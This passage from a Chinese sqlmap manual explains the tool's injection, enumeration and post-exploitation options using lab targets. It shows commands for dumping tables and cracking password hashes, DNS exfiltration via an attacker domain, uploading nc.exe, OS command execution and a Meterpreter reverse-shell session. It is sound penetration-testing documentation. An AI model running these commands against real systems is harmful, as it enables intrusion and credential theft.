如代表 True 的页面 title 为`Welcome`，代表 False 的页面 title 为`Forbidden`，
就可以使用参数`--titles`让 Sqlmap 依据 title 来判断 True 或 False。

> 参数：`--text-only`

若是 HTTP 响应体中有许多诸如 JavaScript 之类的活动内容，可以使用参数`--text-only`让 Sqlmap 只专注于纯文本内容。

#### 检测时所用技术

> 参数：`--technique`

此参数用于指定检测注入时所用技术。默认情况下 Sqlmap 会使用自己支持的全部技术进行检测。
此参数后跟表示检测技术的大写字母，其值为 B、E、U、S、T 或 Q，含义如下：

- B：Boolean-based blind（布尔型注入）
- E：Error-based（报错型注入）
- U：Union query-based（可联合查询注入）
- S：Stacked queries（可多语句查询注入）
- T：Time-based blind（基于时间延迟注入）
- Q：Inline queries（嵌套查询注入）

可以用`--technique ES`来指定使用两种检测技术。`--technique BEUSTQ`与默认情况等效。

想要访问文件系统或是 Windows 的注册表就一定要添加`S`进行多语句查询注入测试。

### 注入

#### 基于时间延迟注入中延时设置

> 参数：`--time-sec`

用此参数设置基于时间延迟注入中延时时长，默认为 5 秒。

#### 联合查询注入中列数设置

> 参数：`--union-cols`

在进行联合查询注入时，Sqlmap 会自动检测列数，范围是 1 到 10。当 level 值较高时列数检测范围的上限会扩大到 50。

可以用此参数指定列数检测范围，如`--union-cols 12-16`就会让 Sqlmap 的列数检测范围变成 12 到 16。

#### 联合查询注入中字符设置

> 参数：`--union-char`

默认情况下 Sqlmap 进行联合查询注入时使用空字符（NULL）。但当 level 值较高时 Sqlmap 会生成随机数用于联合查询注入。
因为有时使用空字符注入会失败而使用随机数会成功。

使用此参数可以指定联合查询注入中使用的字符，如：`--union-char 123`。

`联合查询注入中使用的字符`究竟是什么意思呢？请看下面两个例子：

第一个例子，不使用`--union-char`，默认情况下联合查询注入中使用的字符为空字符（NULL）：

```stylus
python sqlmap.py -u "http://192.168.56.101/user.php?id=001" --technique U -v 3
```

部分输出为：

```pgsql
[10:59:15] [PAYLOAD] 001 UNION ALL SELECT NULL,CONCAT(0x71707a6271,0x66546c7770497458576f6455476761654654745744684c5062585971794c556d55454a6c49525675,0x7162767671),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- FAcV
[10:59:15] [PAYLOAD] 001 UNION ALL SELECT NULL,NULL,NULL,NULL,NULL,NULL,CONCAT(0x71707a6271,0x6b43674e76687959526b6452627255787373675a6f5a436f7266756d49424547496d506779456170,0x7162767671),NULL,NULL,NULL,NULL,NULL-- caXD
```

第一个例子，使用`--union-char 123`，指定联合查询注入中使用的字符为`123`：

```stylus
python sqlmap.py -u "http://192.168.56.101/user.php?id=001" --technique U -v 3 --union-char 123
```

部分输出为：

```dns
[10:59:30] [PAYLOAD] 001 UNION ALL SELECT 123,123,123,123,123,123,123,123,123,123,123,CONCAT(0x716b707171,0x776c71686e54726659424b49616d68756e64734d45774c4c7163494345794255784557597a484244,0x7178627071)-- aUXO
[10:59:30] [PAYLOAD] 001 UNION ALL SELECT 123,123,123,123,123,123,123,123,123,123,CONCAT(0x716b707171,0x6f5278444767675156496c724563714e6568634c6b5950646a6f4e53516b776d77474e7141425273,0x7178627071),123-- lPHb
```

仔细观察上示两例的输出就能明白`联合查询注入中使用的字符`就是`UNION ALL SELECT XXX, XXX`中的`XXX`。

#### 联合查询注入中表名设置

> 参数：`--union-from`

有些情况下在联合查询中必须指定一个有效和可访问的表名，否则联合查询会执行失败，如在微软的 Access 中。
（也就是说，某些 DBMS 不支持`SELECT 1,2;`这样的语句，SELECT 必须有 FROM。）
用此参数指定这个表名，如：`--union-from=users`。

#### DNS 泄露攻击

> 参数：`--dns-domain`

SQL 注入中的 DNS 泄露攻击详情见论文[《Data Retrieval over DNS in SQL Injection Attacks》](http://blog.csdn.net/wn314/article/details/arxiv.org/pdf/1303.3047.pdf)。

假设攻击者控制着某域名（例如：attacker.com）的域名解析服务器，即查询该域名的子域名对应的 IP 地址都会到这台域名解析服务器来查询。
这时攻击者就可以使用`--dns-domain attacker.com`来进行 DNS 泄露攻击。

实际上若是攻击者没有控制任何一台域名解析服务器，那么她可以注册一个新域名，再自己搭建一台域名解析服务器用于接受数据。

#### 二阶注入攻击

> 参数：`--second-order`

有时注入结果显示在别的页面，此时需要用此参数指明显示注入结果的页面，该参数后跟一个 URL。

### 指纹

#### 指纹识别

默认地 Sqlmap 会自动对注入目标进行数据库管理系统指纹识别。

> 参数：`-f` 或`--fingerprint`

若想执行更广泛的数据库管理系统指纹识别可以添加此参数。

> 参数：`-b` 或`--banner`

若想得到更精确的指纹识别结果可以添加此参数，详情见后文。

### 暴力破解

#### 暴力破解表名

> 参数：`--common-tables`

有些情况下用`--tables`不能列出数据库中表名来，如：

- 版本小于 5.0 的 MySQL 没有 information_schema 表
- 微软 Access 的 MSysObjects 表默认不可读
- 数据库用户权限过低无法读取表名

当无法读出表名时可以使用参数`--common-tables`暴力破解表名，
该参数使用的字典是 txt/common-tables.txt，其中存储了常见表名，可以手动编辑该文件。

#### 暴力破解列名

参数：`--common-columns`

有些情况下用`--columns`不能列出数据表中列名来，如：

- 版本小于 5.0 的 MySQL 没有 information_schema 表
- 微软 Access 的 MSysObjects 表默认不可读
- 数据库用户权限过低无法读取列名

当无法读出列名时可以使用参数`--common-columns`暴力破解列名，
该参数使用的字典是 txt/common-columns.txt，其中存储了常见列名，可以手动编辑该文件。

### 列举数据

这些参数用于列举出数据库管理系统信息、数据结构和数据内容。

#### 一键列举全部数据

> 参数：`--all`

使用这一个参数就能列举所有可访问的数据。但不推荐使用，因为这会发送大量请求，把有用和无用的信息都列举出来。

#### 列举数据库系统信息

> 参数：`-b` 或`--banner`

大多数的现代数据库管理系统都有一个函数或是环境变量能够返回数据库管理系统的版本号和最后的补丁级别以及底层的操作系统信息。
通常这个函数是 version()、环境变量是@@version，当然要看目标数据库管理系统了。使用参数`-b`或`--banner`来列举数据库管理系统的这一信息。

下例中的数据库是 Oracle：

```stylus
python sqlmap.py -u "http://192.168.136.131/sqlmap/oracle/get_int.php?id=1" --banner
```

部分输出为：

```mipsasm
[09:54:30] [INFO] fetching banner
web application technology: PHP 5.2.6, Apache 2.2.9
back-end DBMS: Oracle
banner: 'Oracle Database 10g Enterprise Edition Release 10.2.0.1.0 - Prod'
```

下例中的数据库是 Mysql：

```pgsql
[09:56:32] [INFO] fetching banner
back-end DBMS operating system: Linux Ubuntu
back-end DBMS: MySQL >= 5.0
banner:    '5.5.50-0ubuntu0.14.04.1'
```

#### 列举当前用户

> 参数：`--current-user`

使用这一参数有可能将执行 SQL 语句的用户列举出来。

#### 列举当前数据库

> 参数：`--current-db`

使用这一参数有可能将 WEB 应用连接的数据库名列举出来。

#### 列举服务器主机名

> 参数：`--hostname`

使用这一参数有可能将数据库管理系统所在计算机的主机名列举出来，如：

```vim
python sqlmap.py -u "http://192.168.136.131/sqlmap/mysql/get_int.php?id=1" --hostname
```

部分输出如下：

```routeros
[xx:xx:04] [INFO] fetching server hostname
[xx:xx:04] [INFO] retrieved: debian-5.0-i386
hostname: 'debian-5.0-i386'
```

#### 检测当前用户是否是管理员

> 参数：`--is-dba`

使用这一参数有可能能够检测当前用户是否是管理员，若是管理员则返回 True，否则返回 False。如：

```vim
python sqlmap.py -u "http://192.168.56.102/user.php?id=1" --is-dba
```

部分输出为：

```pgsql
[10:05:16] [INFO] testing if current user is DBA
[10:05:16] [INFO] fetching current user
[10:05:16] [WARNING] reflective value(s) found and filtering out
current user is DBA:    True
```

#### 列举数据库管理系统中的用户

> 参数：`--users`

当前用户有读取包含了数据库管理系统中用户信息的系统表的权限时使用这一参数可以列举数据库管理系统中的用户。

#### 列举并破解数据库管理系统用户密码 Hash 值

> 参数：`--passwords`

当前用户有读取包含了数据库管理系统中用户密码 Hash 值的系统表的权限时使用这一参数可以列举数据库管理系统中用户密码 Hash 值。
Sqlmap 会先列举用户，再列举用户密码 Hash 值。

下面是一个以 PostgreSQL 为目标的例子：

```stylus
python sqlmap.py -u "http://192.168.136.131/sqlmap/pgsql/get_int.php?id=1" --passwords -v 1
```

部分输出如下所示：

```prolog
back-end DBMS: PostgreSQL
[hh:mm:38] [INFO] fetching database users password hashes
do you want to use dictionary attack on retrieved password hashes? [Y/n/q] y
[hh:mm:42] [INFO] using hash method: 'postgres_passwd'
what's the dictionary's location? [/software/sqlmap/txt/wordlist.txt]
[hh:mm:46] [INFO] loading dictionary from: '/software/sqlmap/txt/wordlist.txt'
do you want to use common password suffixes? (slow!) [y/N] n
[hh:mm:48] [INFO] starting dictionary attack (postgres_passwd)
[hh:mm:49] [INFO] found: 'testpass' for user: 'testuser'
[hh:mm:50] [INFO] found: 'testpass' for user: 'postgres'
database management system users password hashes:
[*] postgres [1]:
  password hash: md5d7d880f96044b72d0bba108ace96d1e4
  clear-text password: testpass
[*] testuser [1]:
  password hash: md599e5ea7a6f7c3269995cba3927fd0093
  clear-text password: testpass
```

Sqlmap 不仅会列举出密码 Hash，还会解析密码 Hash 格式，并询问用户是否要通过密码字典的方式破解 Hash 值寻找出明文密码。

若想只枚举特定用户的密码使用参数`-U`指定用户，可用`CU`来代表当前用户，如：

```stylus
python sqlmap.py -u "http://192.168.56.102/user.php?id=1" --password -U CU
```

部分输出如下：

```nestedtext
database management system users password hashes:
[*] root [1]:
    password hash: *81F5E21E35407D884A6CD4A731AEBFB6AF209E1B
    clear-text password: root
```

#### 列举数据库管理系统的用户权限

> 参数：`--privileges`

当前用户有读取包含了数据库管理系统中用户信息的系统表的权限时使用这一参数可以列举数据库管理系统中用户的权限。通过用户权限可以判断哪些用户是管理员。

若想只枚举特定用户的权限使用参数`-U`指定用户，可用`CU`来代表当前用户。

若目标是微软的 SQL Server，这一参数会列出每个用户是否是管理员而不列出每个用户的具体权限。

#### 列举数据库管理系统的用户角色

> 参数：`--roles`

当前用户有读取包含了数据库管理系统中用户信息的系统表的权限时使用这一参数可以列举数据库管理系统中用户的角色。

若想只枚举特定用户的角色使用参数`-U`指定用户，可用`CU`来代表当前用户。

官方手册上说只有目标数据库管理系统是 Oracle 时这一功能才可用，但我在 Mysql 中测试也是可用的。

#### 列举数据库管理系统中的所有数据库

> 参数：`--dbs`

当前用户有读取包含了数据库管理系统中可用数据库信息的系统表的权限时使用这一参数可以列举数据库管理系统中所有数据库。

#### 列举数据库数据库的所有表

> 参数：`--tables`、`--exclude-sysdbs` 和`-D`

当前用户有读取包含了数据库管理系统中可用数据库中数据表信息的系统表的权限时使用参数`--tables`可以列举用参数`-D`指定的数据库中的所有数据表。
若没有用参数`-D`指定数据库，只使用参数`--tables`会列举所有数据库中所有表。如：

```stylus
python sqlmap.py -u "http://192.168.56.102/user.php?id=1" -D DBName --tables
```

使用参数`--exclude-sysdbs`可排除系统数据库。在 Oracle 中要指定 TABLESPACE_NAME 而不是数据库名。

#### 列举数据表的所有列

> 参数：`--columns`、`-C`、`-T` 和`-D`

如权限允许，使用参数`--columns`可以列出用`-D`指定的数据库中用`-T`指定的表中的所有列的名字和数据类型。

若没有指定数据库则会默认使用当前数据库。还可以用`-C`指定感兴趣的某几列这样就不用列出所有列来。

下面是以 SQLite 为目标的例子：

```excel
python sqlmap.py -u "http://192.168.136.131/sqlmap/sqlite/get_int.php?id=1" --columns -D testdb -T users
```

部分输出如下：

```asciidoc
Database: SQLite_masterdb
Table: users
[3 columns]
+---------+---------+
| Column | Type     |
+---------+---------+
| id      | INTEGER |
| name    | TEXT    |
| surname | TEXT    |
+---------+---------+
```

在 PostgreSQL 中，数据库的名字一定是`public`或者是某个系统表
。因为在 PostgreSQL 中只能列举当前数据库或系统数据库中数据，而 WEB 应用连接的数据库别名总是`public`。

#### 列举数据库管理系统的模式

> 参数：`--schema` 和`--exclude-sysdbs`

用户可用此选项列举数据库管理系统的模式。模式列表包含所有数据库、表、列、触发器和他们各自的类型。
同样地，可使用参数`--exclude-sysdbs`排除系统数据库。

下面是的例子测试对象是 Mysql:

部分输出如下：

```gherkin
[...]
Database: mysql
Table: procs_priv
[8 columns]
+--------------+----------------------------------------+
| Column       | Type                                   |
+--------------+----------------------------------------+
| Timestamp    | timestamp                              |
| User         | char(16)                               |
| Db           | char(64)                               |
| Grantor      | char(77)                               |
| Host         | char(60)                               |
| Proc_priv    | set('Execute','Alter Routine','Grant') |
| Routine_name | char(64)                               |
| Routine_type | enum('FUNCTION','PROCEDURE')           |
+--------------+----------------------------------------+
[...]
Database: mysql
Table: ndb_binlog_index
[7 columns]
+-----------+---------------------+
| Column    | Type                |
+-----------+---------------------+
| Position  | bigint(20) unsigned |
| deletes   | bigint(20) unsigned |
| epoch     | bigint(20) unsigned |
| File      | varchar(255)        |
| inserts   | bigint(20) unsigned |
| schemaops | bigint(20) unsigned |
| updates   | bigint(20) unsigned |
+-----------+---------------------+
```

#### 列举表中数据条数

> 参数：`--count`

有时我们只想知道有多少数据而不想知道具体的数据内容，此时就可以使用该参数。如：

```vim
python sqlmap.py -u "http://192.168.21.129/sqlmap/mssql/iis/get_int.asp?id=1" --count -D testdb
```

部分输出如下

```asciidoc
Database: testdb
+----------------+---------+
| Table          | Entries |
+----------------+---------+
| dbo.users      | 4       |
| dbo.users_blob | 2       |
+----------------+---------+
```

#### 列举表中数据

> 参数：`--dump`、`-C`、`-T`、`-D`、`--start`、`--stop` 和`--where`

权限允许时可以列举表中数据。用参数`-D`指定数据库，用参数`-T`指定数据表，用参数`-C`指定目标列。

若只指定了数据表而没有指定数据库则默认使用当前数据库。若没有指定列则列举表中全部列。

下例是以 Firebird 为目标：

```stylus
python sqlmap.py -u "http://192.168.136.131/sqlmap/firebird/get_int.php?id=1" --dump -T users
```

部分输出如下：

```asciidoc
Database: Firebird_masterdb
Table: USERS
[4 entries]
+----+--------+------------+
| ID | NAME   | SURNAME    |
+----+--------+------------+
| 1 | luther | blisset     |
| 2 | fluffy | bunny       |
| 3 | wu     | ming        |
| 4 | NULL   | nameisnull  |
+---+--------+-------------+
```

只使用参数`--dump`和`-D`可以一次性列举整个数据库中所有数据。

Sqlmap 会自动将参数`--dump`列举的数据保存到 CSV 格式文件中，文件具体路径会在 Sqlmap 的输出中给出，如：

```stylus
python sqlmap.py -u "http://192.168.136.131/sqlmap/sqlite/get_int.php?id=1" -D DSSchool --dump
```

结果

```asciidoc
[11:15:27] [INFO] analyzing table dump for possible password hashes
Database: DSSchool
Table: T_SCORESYSTEMTEACHERS
[2 entries]
+-----+----------+-------+---------+----------+
| AGE | NAME     | TITLE | ACCOUNT | PASSWORD |
+-----+----------+-------+---------+----------+
| 21  | neo      | ??    | 001     | 001      |
| 31  | morphine | ??    | 002     | 002      |
+-----+----------+-------+---------+----------+

[11:15:27] [INFO] table 'DSSchool.T_SCORESYSTEMTEACHERS' dumped to CSV file '/home/werner/.sqlmap/output/192.168.56.102/dump/DSSchool/T_SCORESYSTEMTEACHERS.csv'
```

截取的输出中最后一行便是 CSV 文件保存的路径。

若只想列举部分数据可以使用参数`--start`和`--stop`。如只想列举第一条数据可以添加`--stop 1`，
只想列举第二和第三条数据可以添加`--start 1 --stop 3`，可见这是一个左开右闭区间。
区间范围仅在盲注中有效，因为在基于错误信息的注入和联合查询注入中区间范围会被忽略。

除了用区间范围限制列举的数据外，还可以用`--where`参数来限制列举的数据。
`--where`参数会被 Sqlmap 转换成 WHERE 子句，如`--where id>3`会只列举列 id 的值大于 3 的数据。

如你所见，Sqlmap 十分灵活。可以囫囵地列举整个数据库，也可以细致地在表中选择列，在列中又选择特定数据。

#### 列举所有数据库所有表中所有数据

> 参数：`--dump-all` 和`--exclude-sysdbs`

使用参数`--dump-all`可列举所有数据库所有表中所有数据。同样地，可使用参数`--exclude-sysdbs`排除系统数据库。

注意微软 SQL Server 的 master 数据库不属于系统数据库，因为有些管理员会在这个数据库中存储用户数据

#### 在数据库、表、列中搜索

> 参数：`--search`、`-C`、`-T` 和`-D`

可以搜索数据库名，在所有数据库中搜索表名，在所有数据库的所有表中搜索列名。

参数`--search`要和下列参数之一配合使用：

- -C：后跟以逗号分隔的列名，在整个数据库管理系统中搜索
- -T：后跟以逗号分隔的表名，在整个数据库管理系统中搜索
- -D：后跟以逗号分隔的库名，在整个数据库管理系统中搜索

在搜索时，Sqlmap 会询问用户进行精确搜索还是包含搜索。
默认为包含搜索，即搜索的字符串包含于结果中就认为命中。
精确搜索要求搜索的字符串与结果完全相等。

#### 运行自定义的 SQL 语句

> 参数：`--sql-query` 和`--sql-shell`

这一功能允许执行任意的 SQL 语句，Sqlmap 会自动解析给出的 SQL 语句，选择恰当的注入技术并将给出的 SQL 语句打包到 payload 中。

如果查询是个 SELECT 语句，Sqlmap 会返回查询结果。如果 Web 应用使用的数据库管理系统支持多语句查询，Sqlmap 会使用堆注入技术。
但要注意 Web 应用可能不支持堆查询，例如 PHP 使用 Mysql 时不支持堆查询，但使用 PostgreSQL 时支持堆查询。

下例的目标是 SQL Server 2000：

```stylus
python sqlmap.py -u "http://192.168.136.131/sqlmap/mssql/get_int.php?id=1" --sql-query "SELECT 'foo'" -v 1
```

部分输出如下：

```pgsql
[hh:mm:14] [INFO] fetching SQL SELECT query output: 'SELECT 'foo''
[hh:mm:14] [INFO] retrieved: foo
SELECT 'foo':
'foo'1234
```

```stylus
python sqlmap.py -u "http://192.168.136.131/sqlmap/mssql/get_int.php?id=1" --sql-query "SELECT 'foo', 'bar'" -v 2
```

部分输出如下：

```stylus
[hh:mm:50] [INFO] fetching SQL SELECT query output: 'SELECT 'foo', 'bar''
[hh:mm:50] [INFO] the SQL query provided has more than a field. sqlmap will now
unpack it into distinct queries to be able to retrieve the output even if we are
going blind
[hh:mm:50] [DEBUG] query: SELECT ISNULL(CAST((CHAR(102)+CHAR(111)+CHAR(111)) AS
VARCHAR(8000)), (CHAR(32)))
[hh:mm:50] [INFO] retrieved: foo
[hh:mm:50] [DEBUG] performed 27 queries in 0 seconds
[hh:mm:50] [DEBUG] query: SELECT ISNULL(CAST((CHAR(98)+CHAR(97)+CHAR(114)) AS VA
RCHAR(8000)), (CHAR(32)))
[hh:mm:50] [INFO] retrieved: bar
[hh:mm:50] [DEBUG] performed 27 quer123456789101112
```

如你所见，Sqlmap 将提供的 SQL 语句分成了两个不同的 SELECT 语句，并分别返回结果。

参数`--sql-shell`提供一个交互式的 SQL 语句执行环境，支持 Tab 键补全和命令历史记录。如：

```vim
python sqlmap.py -u "http://192.168.56.102/user.php?id=1" --sql-shell
```

部分输出如下：

```pgsql
[15:06:47] [INFO] calling MySQL shell. To quit type 'x' or 'q' and press ENTER
sql-shell> select 'foo';
[15:07:41] [INFO] fetching SQL SELECT statement query output: 'select 'foo''
select 'foo';:    'foo'
sql-shell> select password from mysql.user where user='root';
[15:07:42] [INFO] fetching SQL SELECT statement query output: 'select password from mysql.user where user='root''
select password from mysql.user where user='root'; [1]:
[*] *81F5E21E35407D884A6CD4A731AEBFB6AF209E1B
sql-shell> show tables;
[15:11:15] [INFO] fetching SQL SELECT statement query output: 'show tables'
[15:11:15] [WARNING] something went wrong with full UNION technique (could be because of limitation on retrieved number of entries)
show tables; [1]:
```

## 注入后

### 文件系统控制

#### 清除 Sqlmap 创建的临时表和自定义函数

参数：`--cleanup`

强烈推荐在测试结束后使用此参数清除 Sqlmap 创建的临时表和自定义函数，Sqlmap 会尽可能地清除数据库管理系统和文件系统上的入侵痕迹。

#### UDF 注入

> 参数：`--udf-inject`

UDF 是`user-defined function`的缩写，UDF 是一种针对 MySQL 和 PostgreSQL 的高级注入技术，详情见[《Advanced SQL injection to operating system full control》](http://blog.csdn.net/wn314/article/details/www.slideshare.net/inquis/advanced-sql-injection-to-operating-system-full-control-whitepaper-4633857)。

可以编译 MySQL 或 PostgreSQL 的共享库、DLL（Windows）和共享对象（Linux/Unix）并将这些文件在本机上的路径提供给 Sqlmap 来进行 UDF 注入。
Sqlmap 会先问一些问题然后上传 UDF 文件并创建 UDF 最后根据问题答案执行 UDF。完成 UDF 注入后，Sqlmap 会删除上传的 UDF 文件。

> 参数：`--shared-lib`

添加此参数 Sqlmap 会在运行时询问共享库文件路径。

在 Sqlmap 安装目录的 udf 目录中有许多 UDF 文件，按照 DMBS、操作系统、位数和版本归类，可以直接使用。

UDF: [UDF](http://www.jb51.net/article/51767.htm)

#### 读取文件

> 参数：`--file-read`

当数据库管理系统是 MySQL、PostgreSQL 或微软的 SQL Server 且当前用户有读取文件相关权限时读取文件是可行的。
读取的文件既可以是文件文件也可以是二进制文件，Sqlmap 会处理好的。下例的目标数据库管理系统是 SQL Server 2005：

```vim
python sqlmap.py -u "http://192.168.136.129/sqlmap/mssql/iis/get_str2.asp?name=luther" --file-read "C:/example.exe" -v 1
```

部分输出如下：

```routeros
[hh:mm:49] [INFO] the back-end DBMS is Microsoft SQL Server
web server operating system: Windows 2000
web application technology: ASP.NET, Microsoft IIS 6.0, ASP
back-end DBMS: Microsoft SQL Server 2005
[hh:mm:50] [INFO] fetching file: 'C:/example.exe'
[hh:mm:50] [INFO] the SQL query provided returns 3 entries
C:/example.exe file saved to:
'/software/sqlmap/output/192.168.136.129/files/C__example.exe'
```

然后查看下载的文件：

```vim
$ ls -l output/192.168.136.129/files/C__example.exe
-rw-r--r-- 1 inquis inquis 2560 2011-MM-DD hh:mm output/192.168.136.129/files/C__example.exe
$ file output/192.168.136.129/files/C__example.exe
output/192.168.136.129/files/C__example.exe: PE32 executable for MS Windows (GUI) Intel 80386 32-bit
```

#### 上传文件

> 参数：`--file-write` 和`--file-dest`

当数据库管理系统是 MySQL、PostgreSQL 或微软的 SQL Server 且当前用户有写文件相关权限时上传文件是可行的。
上传的文件既可以是文件文件也可以是二进制文件，Sqlmap 会处理好的。下例的目标数据库管理系统是 MySQL，上传了一个二进制的 UPX 压缩文件：

```vim
$ file /software/nc.exe.packed
/software/nc.exe.packed: PE32 executable for MS Windows (console) Intel 80386 32-bit
$ ls -l /software/nc.exe.packed
-rwxr-xr-x 1 inquis inquis 31744 2009-MM-DD hh:mm /software/nc.exe.packed
$ python sqlmap.py -u "http://192.168.136.129/sqlmap/mysql/get_int.aspx?id=1" -\
-file-write "/software/nc.exe.packed" --file-dest "C:/WINDOWS/Temp/nc.exe" -v 1
[...]
[hh:mm:29] [INFO] the back-end DBMS is MySQL
web server operating system: Windows 2003 or 2008
web application technology: ASP.NET, Microsoft IIS 6.0, ASP.NET 2.0.50727
back-end DBMS: MySQL >= 5.0.0
[...]
do you want confirmation that the file 'C:/WINDOWS/Temp/nc.exe' has been success
fully written on the back-end DBMS file system? [Y/n] y
[hh:mm:52] [INFO] retrieved: 31744
[hh:mm:52] [INFO] the file has been successfully written and its size is 31744 b
ytes, same size as the local file '/software/nc.exe.packed'
```

### 操作系统控制

#### 执行任意操作系统命令

> 参数：`--os-cmd` 和`--os-shell`

若数据库管理系统是 MySQL、PostgreSQL 或微软的 SQL Server 且当前用户有相关权限 Sqlmap 就能利用 SQL 注入执行任意的操作系统命令。

当数据库管理系统是 MySQL 或 PostgreSQL 时，Sqlmap 会通过前面介绍过的文件上传功能上传一个包含用户自定义函数 sys_exec()和 sys_eval()的二进制共享库文件，然后创建这两个用户自定义函数，通过这两个函数之一来执行用户指定的命令。选择哪个函数取决于用户是否想要显示命令执行的标准输出。

当数据库管理系统是微软的 SQL Server 时，Sqlmap 通过存储过程 xp_cmdshell 来执行任意命令。
若 xp_cmdshell 被禁用（SQL Server >= 2005 时默认禁用）Sqlmap 会启用它；
若 xp_cmdshell 不存在，Sqlmap 会创建它。

当用户想要看到命令执行的标准输出时，Sqlmap 使用可列举的注入技术（盲注、带内和基于错误的注入），而当用户不想看到命令执行的标准输出时，堆查询注入技术将被用于执行命令。

下例的目标是 PostgreSQL：

```dockerfile
python sqlmap.py -u "http://192.168.136.131/sqlmap/pgsql/get_int.php?id=1" --os-cmd id -v 1
```

部分输出如下所示：

```routeros
web application technology: PHP 5.2.6, Apache 2.2.9
back-end DBMS: PostgreSQL
[hh:mm:12] [INFO] fingerprinting the back-end DBMS operating system
[hh:mm:12] [INFO] the back-end DBMS operating system is Linux
[hh:mm:12] [INFO] testing if current user is DBA
[hh:mm:12] [INFO] detecting back-end DBMS version from its banner
[hh:mm:12] [INFO] checking if UDF 'sys_eval' already exist
[hh:mm:12] [INFO] checking if UDF 'sys_exec' already exist
[hh:mm:12] [INFO] creating UDF 'sys_eval' from the binary UDF file
[hh:mm:12] [INFO] creating UDF 'sys_exec' from the binary UDF file
do you want to retrieve the command standard output? [Y/n/a] y
command standard output:
'uid=104(postgres) gid=106(postgres) groups=106(postgres)'
[hh:mm:19] [INFO] cleaning up the database management system
do you want to remove UDF 'sys_eval'? [Y/n] y
do you want to remove UDF 'sys_exec'? [Y/n] y
[hh:mm:23] [INFO] database management system cleanup finished
[hh:mm:23] [WARNING] remember that UDF shared object files saved on the file system can only be deleted manually
```

使用参数`--os-shell`可以模拟一个可以执行任意命令的 shell，和`--sql-shell`一样这个 shell 也可以用 Tab 键补全，支持历史记录。

当堆查询不被支持（如 PHP 或 ASP+Mysql）且数据库管理系统是 MySQL 时，仍然可以通过 SELECT 的从句 INTO OUTFILE 在 Web 所在主机的可写目录创建一个 Web 后门，通过这个 Web 后门来执行命令。Sqlmap 支持这一技术并要求用户提供一些用逗号分割的可能是可写目录的路径。Sqlmap 支持以下这些服务器端脚本语言：

ASP
ASP.NET
JSP
PHP

#### 带外 TCP 连接：Meterpreter 及相关

> 参数：`--os-pwn`、`--os-smbrelay`、`--os-bof`、`--priv-esc`、`--msf-path` 和`--tmp-path`

若数据库管理系统是 MySQL、PostgreSQL 或微软的 SQL Server 且当前用户有相关权限 Sqlmap 就有可能在攻击者的主机和数据库所在主机之间建立带外 TCP 连接。根据用户的选择，此连接可以是交互式命令 shell，Meterpreter 会话或图形用户界面（VNC）会话。

Sqlmap 要靠 Metasploit 生成 shellcode，在数据库所在主机执行 shellcode 有以下四种技术：

- 数据库通过 Sqlmap 创建的用户自定义函数 sys_bineval()在内存中执行 Metasploit 的 shellcode。支持 MySQL 和 PostgreSQL。参数`--os-pwn`。
- 通过 Sqlmap 自己的用户自定义函数（MySQL 和 PostgreSQL 中的 sys_exec()，微软 SQL Server 中的 xp_cmdshell()）上传并执行 Metasploit 的`stand-alone payload stager`。参数：`--os-pwn`。
- 利用远程代码执行漏洞[MS08-068](http://blog.csdn.net/wn314/article/details/www.microsoft.com/technet/security/Bulletin/MS08-068.mspx)。攻击者的机器要用 Metasploit 的 smb_relay 监听来自目标机器的连接。要求在 Linux/Unix 上以 root 权限运行 Sqlmap 且目标 DBMS 在 Windows 上以管理员权限运行。参数：`--os-smbrelay`。
- 在微软 SQL Server 2000 和 2005 中可通过存储过程 sp_replwritetovarbin 的堆缓冲区溢出漏洞（[MS09-004](https://technet.microsoft.com/library/security/ms09-004)）在内存中执行 Metasploit 的 shellcode。Sqlmap 有自己的数据执行保护绕过技术可以成功利用漏洞，但需要 Metasploit 生成 shellcode 以便在成功利用漏洞时执行 shellcode。参数：`--os-bof`。

下面是以 MySQL 为目标的例子：

```routeros
python sqlmap.py -u "http://192.168.136.129/sqlmap/mysql/iis/get_int_55.aspx?id=1" --os-pwn --msf-path /software/metasploit

[...]
[hh:mm:31] [INFO] the back-end DBMS is MySQL
web server operating system: Windows 2003
web application technology: ASP.NET, ASP.NET 4.0.30319, Microsoft IIS 6.0
back-end DBMS: MySQL 5.0
[hh:mm:31] [INFO] fingerprinting the back-end DBMS operating system
[hh:mm:31] [INFO] the back-end DBMS operating system is Windows
how do you want to establish the tunnel?
[1] TCP: Metasploit Framework (default)
[2] ICMP: icmpsh - ICMP tunneling
>
[hh:mm:32] [INFO] testing if current user is DBA
[hh:mm:32] [INFO] fetching current user
what is the back-end database management system architecture?
[1] 32-bit (default)
[2] 64-bit
>
[hh:mm:33] [INFO] checking if UDF 'sys_bineval' already exist
[hh:mm:33] [INFO] checking if UDF 'sys_exec' already exist
[hh:mm:33] [INFO] detecting back-end DBMS version from its banner
[hh:mm:33] [INFO] retrieving MySQL base directory absolute path
[hh:mm:34] [INFO] creating UDF 'sys_bineval' from the binary UDF file
[hh:mm:34] [INFO] creating UDF 'sys_exec' from the binary UDF file
how do you want to execute the Metasploit shellcode on the back-end database und
erlying operating system?
[1] Via UDF 'sys_bineval' (in-memory way, anti-forensics, default)
[2] Stand-alone payload stager (file system way)
>
[hh:mm:35] [INFO] creating Metasploit Framework multi-stage shellcode
which connection type do you want to use?
[1] Reverse TCP: Connect back from the database host to this machine (default)
[2] Reverse TCP: Try to connect back from the database host to this machine, on
all ports
between the specified and 65535
[3] Bind TCP: Listen on the database host for a connection
>
which is the local address? [192.168.136.1]
which local port number do you want to use? [60641]
which payload do you want to use?
[1] Meterpreter (default)
[2] Shell
[3] VNC
>
[hh:mm:40] [INFO] creation in progress ... done
[hh:mm:43] [INFO] running Metasploit Framework command line interface locally, please wait..

=[ metasploit v3.7.0-dev [core:3.7 api:1.0]
+ -- --=[ 674 exploits - 351 auxiliary
+ -- --=[ 217 payloads - 27 encoders - 8 nops
=[ svn r12272 updated 4 days ago (2011.04.07)
PAYLOAD => windows/meterpreter/reverse_tcp
EXITFUNC => thread
LPORT => 60641
LHOST => 192.168.136.1
[*] Started reverse handler on 192.168.136.1:60641
[*] Starting the payload handler...
[hh:mm:48] [INFO] running Metasploit Framework shellcode remotely via UDF 'sys_bineval', please wait..
[*] Sending stage (749056 bytes) to 192.168.136.129
[*] Meterpreter session 1 opened (192.168.136.1:60641 -> 192.168.136.129:1689) at Mon Apr 11 hh:mm:52 +0100 2011
meterpreter > Loading extension espia...success.
meterpreter > Loading extension incognito...success.
meterpreter > [-] The 'priv' extension has already been loaded.
meterpreter > Loading extension sniffer...success.
meterpreter > System Language : en_US
OS            : Windows .NET Server (Build 3790, Service Pack 2).
Computer      : W2K3R2
